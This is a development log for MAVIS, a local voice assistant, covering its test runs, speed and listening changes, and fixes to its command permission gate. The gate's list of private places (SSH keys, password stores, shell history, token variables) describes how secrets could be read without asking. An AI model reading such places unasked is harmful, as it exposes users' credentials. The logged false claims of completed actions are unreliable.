1. **Reading private things didn't ask.** `cat`, `grep` and `tail` count as read-only, so the model could read `~/.ssh` keys, a password store or shell history without asking, and say what it found aloud. `echo $SOME_TOKEN` and `printenv` could show keys held in variables, and `wl-paste` could read the clipboard, which §62 had just removed.
   - A command that names a private place now asks first: keys, passwords, keyrings, history, browser profiles, cookies, wallets.
   - So does a command that uses any variable other than `$HOME`, `$USER`, `$PWD` or `$XDG_…` (and awk's `$1` and `$NF`).
   - `printenv` and `wl-paste` are no longer read-only, and `wl-paste` is dropped from the system profile.
2. **A closed password box would come back.** When a root command failed (`pkexec` exits 126 when its window is closed), the model was offered another try, and could ask for the password up to twice more. Now a failed root command is only told about.
3. **A failed command's reason could be lost.** Only standard error was kept. When a command explains its failure on standard output, that is used instead.
4. **Kokoro could still switch voices.** §62 moved Kokoro to the processor when the card filled while speaking, but not when the card was already full as it loaded. Then it failed to load and Piper spoke. Loading now falls back to the processor too.
5. **"Yes" could be decided as "words".** While a question is open, confirm and cancel are functions. But the decision prompt (§63) didn't say that answering counts. If "words" came back, no reply could approve anything. While a question is open, the function choice now says so. Otherwise the wording is the one checked in §63.
6. **Two comments were wrong:** the thinking budget is "several seconds", not "about four", and a constant had been placed in the middle of another one's comment.

**Not changed, but worth knowing:** `pkexec` needs a polkit authentication agent running in the session. niri doesn't start one by itself.

**Evidence:**
- **Proven:** 288 + 290 tests pass, including new ones for private places and for a failed root command. With stand-ins, Kokoro loads on the processor when the card is full, and the decision prompt is unchanged when no question is open. Clippy shows 25 warnings. Ruff is clean.
- **Not run on hardware.**


## 65. The eighth run (2026-11-30): a question muted the volume

**Run:** the log sent covers about 80 seconds, from partway through.

**What happened:**
1. **"What's my volume at?" set the volume to 0, three times.** The model decided "function", which was right: it needed to look the volume up. But the grammar that follows "function" allows every call, and the model picked `volume_set 0`. It then said "Done: volume_set 0. The volume has been set to 0." and offered to adjust it further.
2. **"What is my active window?" and "What am I looking at?"** were decided "function", although the facts named the focused window. The model chose `xprop -root -spy`, an X11 tool that never ends on its own, which the gate held for a yes. It said "Nothing has run yet. Would you like me to run the command…", reading the gate's first sentence out as it was.
3. **"What programs are running?"** ran `ps -C` (it failed), then `ps --help list`, and answered from the help text. The conversation showed MAVIS had made those very calls for the same question a minute earlier, and it repeated them. The history showed its calls but not what they printed, so it couldn't tell they had failed. One reply there ("I see you have one workspace open") was wrong too, and was copied.
4. **"Decided: thin"**: the decision was cut off at 3 tokens, so it counted as no decision.
5. **Replies ended with offers** ("Would you like me to adjust it further?"), against rule 5.
6. **Decisions took 0.4–0.8 s** with a conversation in view, against 0.1 s in the checks. That is the prompt being read; the answer's first token then took 0.05–0.08 s.

**Decisions:**
- **Looking up and doing are separate choices:** words, check, do, think.
  - "check" allows only the functions that look things up (`run_command`, `system_changes`, `update_details`, `user_history`; the core sends them as `lookups`), so a question can't change anything.
  - "do" allows every function. While a question is open, a yes or no counts as "do".
- **Command results stay in the conversation.** They go in after the call, as `<tool_response>`, as Qwen's own template puts a tool's answer. At most 300 bytes are kept, and failures say so.
- **Told outcomes in words:**
  - "Done: volume_set 30" becomes "You have just done this for them: set the speaker volume in percent (30)."
  - The gate's message now opens with the question and ends "It hasn't run, so don't say it has."
  - Rule 19 now says not to read out labels or function names, and to offer nothing more.
- **The decision may take up to 8 tokens.** The grammar still ends it after one word.

**Evidence:**
- **Measured:** the run's log.
- **Proven:** 289 + 291 tests pass, including a command's failure staying in the conversation and the new wording of done facts. With a stand-in model, "check" leads to the lookup-only grammar. Clippy shows 25 warnings. Ruff is clean.
- **Not known yet:** whether the four-way decision keeps §63's accuracy. A one-off check runs it through MAVIS's own engine on 18 requests, including the three that went wrong.


## 66. Think before every action

**Problem:** §65's four choices (words, check, do, think) were checked before the next run, through MAVIS's own engine on 18 requests. They were safe: no question changed anything. But they were wrong too often.
- "check" was chosen for "close this window", "search the web", "it's way too loud" and the arrival time, each followed by a pointless lookup.
- "Hi" was decided "do", and stored a junk fact.
- "What is my active window?" switched workspace.

**What every check had shown:** across the checks so far, every request the model thought through first came out right: volume 30, pause, remember, the arrival time, 17% of 2,340, a week plan, the memory and process commands. Every wrong call came from the quick one-word choice.

**Second check, two candidates, same 18 requests:**
- **A** kept §63's three choices. Anything but "words" thinks first. It got **16 of 18**.
  - Its two misses were mild. For "it's way too loud" it checked the volume first. For the battery it wrote a command whose path drifted into Chinese characters (`devices电池名称`).
  - Times: about 2–3 s for an action, 5–6 s for a lookup, 1–1.4 s for small talk, 7–9 s for sums.
- **B** asked one more one-word question after "function": look or change? Lookups could only look. It got about **11 of 18**.
  - "What's my volume percentage?" was decided "change" and set the volume to 0 again.
  - "Close this window" and "remember…" became lookups.

**Decision:** A.
- The decision is §63's question again: words, function, think. "words" replies straight away. "function" and "think" think first (up to 384 tokens), then reply or call.
- `think = false` removes the thinking, and "function" then replies or calls straight away.
- §65's lookup-only grammar, the `lookups` list and the call-only grammar are removed.
- **Commands are plain printable ASCII:** the grammar's `command` argument can't drift into another script.
- §65's other changes stay: command results in the conversation, done facts in words, the gate's wording, rule 19.

**Evidence:**
- **Measured:** the two checks on the user's machine, as above.
- **Proven:** with a stand-in model, "words" replies without thinking, "function" and "think" think first, and with thinking off nothing thinks. The grammar loads in llama.cpp. 289 + 291 tests pass. Clippy shows 25 warnings. Ruff is clean.
- **Trade-off:** actions are slower than before (2–3 s, against under 1 s). The checks show the faster ways pick wrong, and sometimes harmful, calls.


## 67. Shorter thoughts before a function

**Problem:** after §66, actions took 2–3 s and lookups 5–9 s. The user asked for MAVIS to be as fast as possible while staying precise. Thinking was most of the time, and the thoughts were padded ("Let me check the tools available… Let me make sure that's correct…").

**Tried:**
1. **Prompt lookup decoding** (guessing tokens from text already in the prompt) crashed in llama-cpp-python. A draft model makes it keep scores for every token, but the buffer it sets aside is sized for one batch. Fixing that means a buffer for the whole context: 8192 × 151,936 × 4 bytes, about 5 GB of RAM. Removed.
2. **A cap of 192 tokens on thoughts before a function** ("think" keeps 384). A thought that hits the cap is closed with the wording from the Qwen3 technical report's thinking budget ("Considering the limited time by the user, I have to give the solution based on the thinking directly now."), so the model answers from what it has worked out.

**Check:** the same 18 requests through MAVIS's engine, before and after.
- **Totals:** 89 s before, 78 s after.
- **Lookups** were 1–3 s faster: volume 8.1→5.1 s, battery 6.5→4.7 s, what's playing 8.9→4.6 s.
- **Actions** were unchanged, as their thoughts were already under 192 tokens.
- **Every choice was the same,** except one command that came out cut short: a regex backslash that a JSON string can't hold, `grep -oP '(\`. In use it would fail, and MAVIS could run another.

**Also fixed:** in both runs, "what's playing?" became `search` and "why is the sky blue?" became `web_search`. The model treated them as ways to find things out for itself. Their descriptions now say that they open a page for the user and that the model doesn't see the results.

**Evidence:**
- **Measured:** the speed check.
- **Proven:** 289 + 291 tests pass. Ruff is clean.
- **Not known yet:** whether the new search descriptions change those two answers.

**Next for speed:** speech recognition runs on the processor (about 1–1.5 s). Running it on the graphics card needs cuDNN 9 and cuBLAS for CUDA 12, and might push the voice to the processor.


## 68. Knowing when it's spoken to

**Problem:** the user was on a phone call with MAVIS running, and MAVIS kept talking through it. In "always" mode, every utterance went to the model as a request. The user asked that MAVIS know when it is being spoken to, and when the user is talking to another person or on a call.

**Decision:** judged in layers, the way a person would. No phrase lists.
1. **Its name counts anywhere** ("…, Mavis?"), as does a mishearing of it at the start. `strip_address` no longer takes "mavisalpha" for the name: the name has to be a whole word.
2. **A reply without the name counts only in a conversation.** That means within 20 seconds of MAVIS's last spoken sentence, or of the last thing said to it, or while a yes-or-no question is open.
3. **In a conversation, the model checks first.** One word, under a grammar: was it said to MAVIS ("you"), or to someone else, on a call, or to themselves ("other")? This runs before the decision of §63/§66.
4. **During a call, only its name counts.** A call is another program recording from a microphone:
   - read from `pactl -f json list source-outputs`, through PipeWire or PulseAudio;
   - MAVIS's own capture is left out (same process), and so are paused streams and streams recording a speaker monitor, such as a visualiser.
   - A call on a separate phone can't be seen. Layers 2 and 3 cover it: outside a conversation nothing gets through without the name, and inside one the model's check does.
5. **What wasn't said to MAVIS is dropped:**
   - Anything stopped by the name, call or conversation rules never becomes a request.
   - Anything the model judges "other" is removed from the conversation ring, and MAVIS's own speech, which the microphone paused, resumes.
   - The log says why something was dropped, but not what was said.

Push to talk is unchanged: what's said after the hotkey always counts.

**Evidence:**
- **Proven:** 292 + 294 tests pass, including the name anywhere, a call app found among recording streams (with MAVIS itself, a paused stream and a visualiser left out), and what the model judged "other" being forgotten. With a stand-in model, an "other" judgment returns without answering. Clippy shows 25 warnings. Ruff is clean.
- **Not known yet:** how well the model tells the two apart. A one-off check runs it on 13 lines after a conversation: 5 said to MAVIS, 6 to others, 2 answers to its question.

**After the check:**
- **The first wording answered "other" to all 13 lines.** It asked about "their last message", and from the model's side that was the question itself, so every follow-up without the name would have been dropped.
- **Three wordings that quote what was said were checked on the same lines:**
  - "me or other": 10 of 13.
  - "yes or no": 8 of 13.
  - "mavis or someone": **11 of 13**. Its two misses: "open the browser" went to someone (the user says it again with the name), and "no, tell him I said tomorrow" went to MAVIS.
- **"mavis or someone" is built in.** For a call on the computer, call detection decides, not the model. For a call on a separate phone, this check is the only filter, so a line like the second miss can still get through.


## 69. The work engine: building projects over hours or days

**Context:** the user set out the product's direction in a written summary (1 December 2026).
- MAVIS is meant to be a general-purpose, local-first assistant that carries tasks through to the end, and doesn't stop at advice.
- Building a whole application is the core case. It may take hours or days.
- A project must pause and resume whenever the user asks.
- Completion claims must rest on evidence: if MAVIS says it has completed something, it should be able to show how it knows.

**Decision:** the direction is adopted as Phase 8.7, ahead of the Skills Platform:
- task records and a lifecycle with pause, resume and checkpoints;
- an evidence log;
- a version-controlled workspace per project;
- the build loop;
- a context manager;
- models loaded for the work at hand.

The existing planner, event bus and executor are extended rather than replaced.

**Reasoned:**
- **Small checked steps:** in the checks of §63 and §66, Qwen3-4B still made wrong one-shot choices. Long work therefore has to be built from small steps, each checked against real results, with the project's state on disk rather than in the model's context.
- **Larger models for project work:** over hours, a larger local model that runs more slowly is an acceptable trade. It is loaded only while a project runs, and only where the machine allows it.
- **Task engine first:** the lifecycle and evidence log are what software projects, research and documents all depend on, so they come first.

**Open:** whether MAVIS should be offline by default, going online only when asked. This is for the user to decide.


## 70. Review before the ninth run

The user asked for a thorough check of everything before the next run. Tests, clippy and ruff were clean. Reading the code found three bugs and one breach of a development rule, all in §68:

1. **A follow-up to someone else cut MAVIS off.** When the user spoke while MAVIS was talking, playback paused. The router then ended it for good on any request, before the model had judged whether it was said to MAVIS at all. If the verdict was "someone", the resume came too late: the reply was gone.
   - Now a request heard without the name ("conversation") leaves playback paused.
   - If the model judges it said to someone else, the reply resumes.
   - If the model judges it said to MAVIS, the worker marks its answer `heard` and the planner ends the paused reply before the new one starts.
2. **A conversation with someone nearby could keep the window open indefinitely.** Every reply heard in the window renewed it, including ones the model then judged said to someone else. With 11 of 13 right in the check, some of those would have reached MAVIS.
   - Now only its name (or push to talk) and MAVIS's own speech open or renew the window.
3. **The log gave no way to tell why speech was being dropped.** A program that keeps the microphone open all the time, such as a voice effects app, would make every utterance look like a call.
   - Now the log names the program, never what was said.
4. **The call check blocked the core.** `pactl` ran as a blocking process inside the async speech task, breaking the rule "never block the async runtime". It now uses `tokio::process`.

**Known limit:** a first word one letter away from "Mavis", set off by a comma (such as "Davis, …"), counts as being named. This comes from the older handling of mishearings.

**Evidence:**
- **Proven:** 293 + 295 tests pass. A new test checks that a checked follow-up ends the paused reply and an unchecked one doesn't. The call check returns the program's name. Clippy shows 25 warnings. Ruff is clean.
- **Not run on hardware.**


## 71. The ninth run (2026-12-02): MAVIS took its own microphone for a call

**Run:** the log sent covers about 2.5 minutes, from partway through.

**What happened:**
1. **Follow-ups without its name were all dropped:** "not said to me (PipeWire ALSA [mavis_core] is using the microphone)". That stream was MAVIS's own capture, which goes through PipeWire's ALSA plugin. The process-id check didn't recognise it, so MAVIS counted itself as a call and answered only to its name.
2. **Named requests worked:** pause, workspace 2, workspace 1 ("Mavis suits to Workspace 1", misheard, and still understood), the battery. Each took about 3–5 s from the end of speech to the action, and thinking was most of that.
3. **The battery took 12 s:**
   - The model guessed the device path (`/org/freedesktop/UPower/Device/0`) and got an empty device.
   - It decided "function" on the result, thought for 4 s, and answered.
   - Meanwhile the user asked again, so a second answer followed.
   - Command learning, which runs what worked before, is the fix for the first part.
4. **Mishearings:** "bowling percentage" for battery, "Worksplace", "suits" for switch.
5. **The log showed decisions and actions but not what MAVIS said,** so the replies couldn't be judged.

**Decision:**
- **MAVIS's own streams are recognised** by process id, by binary name, or by the `[binary]` in the ALSA plugin's stream name.
- **What MAVIS says is logged** ("Executor: saying …"), alongside what it heard.

**Evidence:**
- **Measured:** the run's log.
- **Proven:** 293 + 295 tests pass, including MAVIS's stream through the ALSA plugin with another process id or none. Clippy shows 25 warnings.
- **Not known yet:** why the process id differed. A second MAVIS left running would look the same, and is now recognised too.


## 72. A key to switch listening off and on

**Request:** the user wants always-listening to stay the default, with a key that turns it off and on again.

**Decision:**
- **The existing hotkey now does this in always mode.** That's `toggle_listen.sh` bound in the compositor; the user binds it, MAVIS doesn't edit the compositor's config. A tap on the orb does the same, unless it's answering a question. Before, both did nothing in always mode.
- **While off:**
  - nothing from the microphone is heard;
  - the orb shows its asleep state, also whenever it would otherwise rest at idle.
- **Pressing again** switches listening back on.
- **Each run starts listening.** Push-to-talk is unchanged.

**Evidence:**
- **Proven:** a test switches always-listening off and on with the toggle. 293 + 295 tests pass. Clippy shows 25 warnings.
- **Not run on hardware.**

## 73. A new orb

**Request:** the orb looked plain. The user compared previews (glass, halo ring, nebula, voice blobs, an eye, black holes side-on and face-on, then black holes and marbles that turn freely) and their own "Unified Cognitive Core" design. They chose that design, turning freely in every direction like a glass marble, with:
- no change in size;
- their colour swaps;
- speaking and asking looking the same and moving with MAVIS's voice, "like those widgets audiopulse reacts to sounds".

**Decision:**
- **The look** (`ui/marble.rs`): tinted glass with a rim and a fixed highlight; broken circuit arcs, two dotted rings, spokes and a bright centre with rays.
- **Turning freely without gaps:**
  - The rings are nested shells inside the marble, so they look round from every side.
  - The marble's rotation (round three axes at unrelated speeds) moves what's on them: the breaks in the arcs, the dots and the spokes.
  - A flat disc turning in 3D was tried first. It left empty glass whenever it tipped, unlike a marble.
- **A fixed size:**
  - Breathing shows as light, not size.
  - Listening's spreading ring now stays inside the glass.
  - The one exception is a slight pulse (up to 10%) while MAVIS talks.
- **Colours:**

  | Colour | States |
  |---|---|
  | Blue | Idle, Listening |
  | Violet | Thinking |
  | Amber | Speaking, Asking, Celebrating |
  | Emerald | Working |
  | Arctic, dimmed | Asleep |
  | Crimson | Error |

- **Following MAVIS's voice:**
  - Playback is an external player, but the core has each sentence's WAV before playing it.
  - It turns the WAV into a loudness curve with one reading every 20 ms, against the sentence's loudest moment.
  - It steps through the curve in time with the player, holding still while playback is paused.
  - The orb reads that level each frame. It jumps up at once and falls away by 0.92 a frame, like an audio meter.
  - It's a single shared value, because the executor is created before the orb and is rebuilt if it crashes.
- **What moves the orb:** MAVIS's voice while it speaks or asks, the microphone only while listening, nothing otherwise. Before, the microphone stirred every state, so a noisy room would have moved the idle orb.

**Evidence:**
- **Proven:** 301 + 303 tests pass, including:
  - the size staying fixed across 40 frames in five states;
  - the pulse growing with the voice;
  - speaking and asking drawing the same;
  - the loudness of a test WAV (silence, then a tone) read every 20 ms;
  - which sound each state follows.
- Clippy shows the same 25 warnings.
- **Measured:** the Rust renderer's frames were dumped and match the preview. A frame takes about 2.2 ms in a debug build.
- **Not known yet:**
  - how it looks on the user's screen;
  - whether the orb runs slightly ahead of the voice, since the player takes a moment to start.

## 74. A short run to see the orb (2026-12-03)

**What happened:** about 1.5 minutes from a terminal copy of the log, which is missing the session's start. The user found replies slow.

1. **Where the time went**, for "Close the active window.":

   | Step | Time |
   |---|---|
   | Speech to text (CPU) | 2.0 s |
   | Check of who it was said to | 0.7 s |
   | Decide | 0.1 s |
   | Thought | 3.2 s |
   | Answer | 1.0 s |

   Thoughts before a function ran into their 192-token cap in five of seven cases, at about 4.1 s each.
2. **A decided function often ended in words:**
   - It decided "function" 7 times. 3 called one; 4 replied in words only.
   - "Close the active window" got "I'll close the active window for you" and nothing ran. The next request copied that reply word for word.
   - "Could you please repeat it?" got "I've closed the active window for you. It was Kitty." That's false: nothing was closed, and the question had just expired.
3. **Answers were ignored:**
   - "Yes, close it for me, please.", "Yes, it's a cutie terminal…" and "I'm sorry, I didn't catch that" were each judged said to someone else. Each came 4–5 s after MAVIS stopped speaking.
   - "Open right now." was dropped as outside the conversation. The 20 s were counted from when MAVIS's reply was queued, and the reply took 11 s to say.
4. **"kitty" was heard as "QD", "cutie" and "kiddie".** Whisper's prompt lists the installed apps alphabetically up to 250 characters, which stops before "kitty"; the open apps weren't put first.
5. **One sentence was split in two** at a pause: "It's kitty terminal that is" / "open right now".
6. **"Close Kitty on workspace 2" only switched workspace.** It then said it would close the window there; there's no action for one particular window.
7. **The history held a raw `sudo pacman -Syu` tool call** inside a reply to "System Update", from before the log starts. Whether it asked or ran can't be told from this log.

**Decision:**
- **The conversation is timed from when MAVIS finishes speaking.** Each sentence is re-timed when its playback ends.
- **Speech in the first 8 s after MAVIS finishes is an answer to it.** The model isn't asked who it was said to. While MAVIS is still speaking, it still is, so someone talking over MAVIS doesn't cut it off unchecked. Calls are ruled out before either.
- **Whisper expects the apps open right now first,** read from the window list for each utterance, then the installed apps.
- **Points 2 and the thought length go to a check first,** because they change what the model does. `check_function.py` runs twelve requests (the log's, plus controls) four ways: 192- or 96-token thoughts, each ending in a reply or a call, or in a call only.

**Evidence:**
- **Measured:** the run's log.
- **Proven:** 305 + 308 tests pass, including:
  - the re-timing;
  - when speech counts as a reply, a conversation or neither;
  - open apps leading Whisper's list.
- Clippy shows the same 25 warnings.
- **Reasoned, not measured:** that 8 s after MAVIS finishes is short enough not to take someone nearby for an answer.
- **Not known yet:**
  - the check's results;
  - points 5 to 7.

## 75. Simple tasks fast

**Request:** "simple tasks like opening and closing apps, brightness, battery, bluetooth, wifi and stuff like those should be instant"; summarising files can take time.

**Why they weren't:**
- Every function call was thought through first (§66), at 2–4.5 s. That was added because a quick pick, made without thinking, set the volume when asked what it was.
- The device state wasn't in the facts, so questions about it needed a function.

**Decision:**
- **The device state is a fact** (`system/state.rs`):
  - battery from sysfs, volume from wpctl or pactl, brightness from the backlight;
  - Wi-Fi from nmcli, Bluetooth from bluetoothctl;
  - read for every request, in parallel, 500 ms each at most; a part that can't be read is left out.
- **The decide step's "words"** now includes "any question the facts above already answer".
- **The flow after deciding:**
  - **words:** a reply.
  - **function:** a call, picked straight away with a call-only grammar. If it's a command or a look-up (`run_command`, `system_changes`, `update_details`, `user_history`, `remember`, `user_name`), it's thought through (192 tokens) and picked again.
  - **think:** thought through (384 tokens), then a reply or a call. Forcing a call after thinking set the volume to 40 when asked what it was, even though the thought said no function was needed.
- **"Already":** `volume_set`, `brightness_set`, and Bluetooth or Wi-Fi on/off to what already is aren't run. The model is told "Nothing was done: Bluetooth is already on" and says so. This also covers "Is Bluetooth on?" when the model calls `bluetooth_on`.
- **A yes check first:** while MAVIS waits for an answer, a one-word check (yes, no or other) runs first. A yes becomes `confirm` without deciding or thinking. A "no" goes on to the usual flow, because the check never answered "no".

**Evidence:**
- **Measured,** `check_function.py` on the user's machine, 11 requests:
  - Ending in a call only fixed "What's my volume?" ending in "Let me run a command…" with nothing run. It changed nothing else.
  - A 96-token thought cost one look-up its command.
- **Measured,** `check_instant.py`, 22 requests, with the device state in the facts:
  - The 14 simple actions took 0.6–0.9 s picked straight away against 2.1–4.5 s thought through, with the same picks in 12. Of the others, one was equally right; the misheard "Mavis calls the Active Window" became `open kitty`.
  - All 5 questions went to function or think, and the forced call set what was asked about.
  - The yes check got 8/11: every yes and every "other" right, every no as "other".
- **Measured,** `check_instant2.py`, 23 requests × 3 decide wordings, the flow above, and 4 yes-check wordings:
  - The chosen wording answered volume, battery, brightness, workspace and "connected to the internet?" from the facts.
  - It picked `system_changes` for "What did I install this week?" (the others picked `user_history`).
  - Only "Is Bluetooth on?" still called `bluetooth_on`, which "already" now answers.
  - The actions stayed at 0.6–0.9 s.
  - No yes-check wording ever answered "no"; "go/stop" made more mistakes.
- **Proven:** 308 + 311 tests pass, including:
  - the state's fact line and its parsing of wpctl, pactl, nmcli and bluetoothctl output;
  - "already";
  - the worker's three paths, in a dry run with a stand-in model.
- Clippy shows the same 25 warnings; ruff is clean.
- **Not known yet:**
  - how a "no" fares in the usual flow;
  - how long reading the state takes on the user's machine (bluetoothctl is the slowest);
  - whether replies drag in the state unasked. "Thanks, that's all" got "I'll keep the screen brightness at 70% and the volume at 40%…" in the checks.

## 76. Resources: use what the job needs

**Request:** don't run the machine at 80–100% for long. Startup and project work may use more, about 60–70% for projects. Everyday answers should be effortless, "rather than pushing resources just because its available", because MAVIS is always on and spikes after every answer add up.

**What was found:**
- **The orb redrew at the screen's refresh rate**, 120–144 times a second on the Wayland overlay. A frame takes 0.8 ms in a release build (measured) and about 2.2 ms in the debug build `cargo run` makes. That's up to a third of a core, all the time.
- **Whisper, Kokoro on the processor, and any model layers on the processor used every core.**
- **Models unloaded after 5 minutes,** so speaking after a break reloaded 2.5 GB first.

**Decision:**
- **Everyday work uses at most half the cores** (`[worker] cpu_share = 0.5`, in `resources.py`): Whisper's `cpu_threads`, the language model's `n_threads`, and Kokoro's torch threads.
- **The orb draws 30 frames a second, 10 asleep,** and at the screen's rate only while being dragged.
  - The overlay waits out the rest of the frame before drawing; the window uses its update limit.
  - The voice and microphone levels fade by time, 0.92 per 60th of a second, so they look the same at any rate.
- **Models stay loaded for 30 minutes unused.** Loaded and idle costs memory only; reloading is a spike.
- **Each request logs its processor use** ("chat: 1.2s, 0.9 cores on average (11% of the processor)"), so the next run shows where the load is.
- **Planned, recorded in PHASES 8.7.6:** project work at about 60–70% at most, paced, watching temperatures. While a project holds the language model, simple tasks go to a small model on the processor.
- **The README recommends `cargo run --release` for everyday use.**

**Also corrected:** a small model for simple tasks, suggested before this, would move work from the graphics card onto the processor on machines that have a graphics card. So it's for machines without one, and for when the 4B is busy with a project.

**Evidence:**
- **Measured:** the orb's frame costs above.
- **Proven:**
  - 310 + 313 tests pass, including the frame rates and the fade being the same at 30 and 60 frames a second;
  - the thread share and the usage log, run in the worker with a stand-in model.
- Clippy shows the same 25 warnings; ruff is clean.
- **Not known yet:**
  - the processor use on the user's machine per answer, which the new log will show;
  - whether half the cores slows hearing noticeably. Speech to text on the graphics card, next, takes it off the processor altogether.

## 77. A built-in model and a work model

**Request:** "smaller tasks uses built in llm and heavier tasks such as end to end projects use models", so the work model is kept for real work. MAVIS should also run for everyone, "not just people with graphics card".

**Decision:**
- **The built-in model is Qwen3-1.7B** (`[builtin]`), always loaded, on the graphics card if there is one and otherwise the processor. It:
  - decides;
  - replies;
  - picks named actions;
  - does the yes check;
  - folds the conversation summary.
- **The work model is Qwen3-4B** (`[model]`). The built-in model hands it what needs thinking, and any command or look-up it picks. The work model thinks it through (192 tokens before a call, 384 for a plan) and answers.
  - It's loaded only then and unloaded 5 minutes after its last job (`work_idle_timeout`).
  - Loading steps down from all layers on the graphics card to 20, then none, if memory is short.
- **Without the 1.7B file,** the 4B does everything as before.
- **The "was that said to me?" check is gone.** Speech without MAVIS's name counts:
  - while its question is open;
  - within 8 s after it finished speaking or was called by name, unless MAVIS is still talking.
  
  Otherwise its name is needed. Calls are still ruled out first.
- **Two fixes made for small models, which help any model:**
  - When the model picks the website "brave.com" and the user didn't say it, the installed app of that name opens.
  - Switching to the workspace the user is on says so instead of doing nothing.

**Considered:**
- **Qwen3-0.6B:** it made up an answer for "What did I install this week?" and refused disk space instead of handing them over.
- **A simpler decision wording** (change, answer, or a bigger job): it made both small models worse.
- **Keeping the 4B loaded for the "said to me?" check alone:** that would hold it in memory all day.

**Evidence:**
- **Measured,** `check_small.py` and `check_builtin.py`, on the user's machine, 23 requests, with the 1.7B and the current wording:
  - 14 of 15 actions right on both the graphics card and the processor. The misses were safe: a spoken "Call the wifi_off function…" on the processor, and "dim the screen" handed over on the graphics card.
  - All 4 heavier jobs handed over.
  - Questions answered, handed over, or answered by "already" (now also for workspaces); none set anything.
  - About 0.5 s a request on the graphics card and 2.2 s on the processor, using about 1.7 GB.
  - The yes check caught 6 of 12 and never took anything else for a yes.
  - Every small model and wording got 4–6 of 11 on "said to me?".
  - Chat was natural.
- **Proven:**
  - 310 + 313 tests pass, including when speech without the name counts, the website-to-app fix, and the workspace fix.
  - A dry run with stand-in models: a named action stays on the built-in model, and a command goes to the work model and is thought through.
- Clippy shows the same 25 warnings; ruff is clean.
- **Not known yet:**
  - how the two models share the user's 6 GB graphics card with the voice;
  - how follow-ups feel with 8 seconds.

---

## 78. The tenth run (2026-12-04): words meant for the model, read out

**What happened:** about 4 minutes. The built-in model was quick (0.2–0.6 s to decide, under 0.9 s to reply), but around it:

1. **MAVIS read out its own notes.** Outcomes reach the model as notes to put in its own words. The 1.7B copied them, so the user heard "Ask the user whether you should close … It hasn't run, so don't say it has." and "Nothing was done: the user is already on workspace 1."
2. **The work model crawled.** With the 1.7B and the voice already on the 6 GB graphics card, the 4B failed to load whole and fell back to 20 layers on the card; one thought took 19 s for 193 tokens.
3. **Questions became actions.** "What's the active window?" was answered with closing that window (MAVIS asked first). "How many workspaces do I have open?" switched to workspace 3: handed over as a function, the work model worked out the answer was 3, then had to pick a call.
4. **A yes after the question had timed out did nothing,** without a word.

**Decision:**
- **Outcomes are set as a task with two worked examples** (`report_messages`): the note, then "speak to the user about it in one short sentence of your own, talking to them as 'you'". A reply that still holds words meant for the model ("the user", "don't say", "nothing was done") isn't said: the work model words it instead.
- **One language model on the graphics card at a time.** When something is handed over, the built-in model is unloaded first. While the work model is loaded it answers everything, and once it's unloaded after 5 idle minutes the built-in model comes back.
- **The work model always may reply** after thinking, never only call.
- **A question the built-in model answers with an action is handed over** to be thought through, instead of acted on. A question is what Whisper wrote with a question mark.
- **Yes or no with no question open** says the question had timed out.

**Considered:**
- **Rewriting every outcome as a sentence fit to say as it is:** they're also how the work model learns what happened, and it worded them well; the guard catches what the examples miss.
- **Turning the voice volume of the microphone down** is the user's: the input was clipping (`wpctl set-volume @DEFAULT_AUDIO_SOURCE@ 10%-`).

**Evidence:**
- **Measured,** from the run's log: the replies and timings above, and the work model's fallback to 20 layers.
- **Proven:** 311 + 314 tests pass, including a yes with no question waiting. Clippy shows the same 25 warnings; ruff is clean.
- **Reasoned, not run:** whether the examples stop the 1.7B copying. The model can't be loaded here; the guard is there for when they don't.

---

## 79. Audit after the tenth run

**Request:** a full audit of everything so far, "I would rather see some results on test then be everything buggy like last test".

**Found, from the tenth run's log and the code:**
1. **The built-in model saw almost no conversation.** It was set to 4096 tokens, but the instructions and actions take about 3,500 and room is kept for the reply, so the oldest turns were cut, and with them MAVIS's own question. The checks behind §77 had run at 8192. With no question in view the yes check never ran, and "Mavis?" was handed over and taken as a yes.
2. **Anything but a clear yes could still confirm.** The yes check only told yes from not-yes, and the model could then pick confirm anyway: the work model confirmed closing Brave on "I asked you to close time, see if Mavis", a complaint. Only the timeout saved it.
3. **An answer said in time lapsed while it was worked out.** The 20 seconds ran from when the action was held, and the work model took 20 more on the answer.
4. **A follow-up while MAVIS was thinking was dropped** as not said to it ("I asked you what the active window was"), 15 seconds after it was called by name, with no reply yet.
5. **Questions answered with an action** would all have gone to the work model under §78's fix, polite requests ("Can you turn the volume down?") too.
6. **A late yes** found no question open and nothing to tell it so; and after thinking, the model in its everyday role still had to make a call.
7. Smaller: a tools report with a question open would have run the yes check on a note; the worker didn't unload the built-in model on shutdown; `generate` used the work model.

**Decision:**
- **The built-in model sees 8192 tokens,** as checked. Only one model is on the graphics card, so there's room.
- **The yes check answers yes, no or other, after worked examples.** Yes confirms and no cancels straight away. Other takes confirm and cancel off what the model may pick, for the built-in model and for the work model it may hand over to. The open question comes from the facts, not from whatever MAVIS said last.
- **What's said while a question is open keeps it open** for up to 60 seconds while it's worked out, then the usual window applies. A question that lapsed is in the facts for 2 minutes, so a late yes is told it timed out.
- **Called by name and not answered yet,** speech without the name counts, for up to 45 seconds.
- **A question answered with an action gets a one-word check,** do or tell, on the same model; "tell" is answered from the facts. Requests are acted on as before.
- **After thinking, a reply is always allowed.**
- Reports are never taken for an answer; the built-in model unloads on shutdown; `generate` uses the model in use.

**Considered:**
- **Taking confirm off whenever the yes check isn't sure, without examples:** the 1.7B called "Sure." and "Go for it." "other" in §77's check, so half the yeses would never confirm.
- **Keeping questions with the work model (§78):** right, but a polite request would wait several seconds for a 4B load.
- **Starting the 20 seconds when MAVIS finishes asking:** it needs the voice and the gate tied together; holding the question while an answer is worked out covers the case that failed.

**Evidence:**
- **Measured,** from the tenth run's log: two and four oldest turns cut on most requests; no yes check logged on two answers; the confirm picked for "Mavis?" and for the complaint; the window expiring 5 seconds before the answer came back; the follow-up dropped 15 seconds after "Mavis?".
- **Proven:**
  - 313 + 316 tests pass, including an answer heard in time, a lapsed question remembered, and follow-ups while MAVIS is on a request. Clippy shows the same 25 warnings; ruff is clean.
  - A dry run of the engine with a scripted stand-in: yes confirms and no cancels with one check; a complaint can't confirm, and the grammar handed to the work model has no confirm; a question picked as an action is answered after "tell"; a polite request is acted on after "do"; a plain request takes no extra step; the work model may reply after thinking.
- **Reasoned, not run:** how well the 1.7B does the two checks and the wording with examples. `check_eleven.py` measures that on the user's machine before the next run.

---

## 80. The yes check, measured on the built-in model

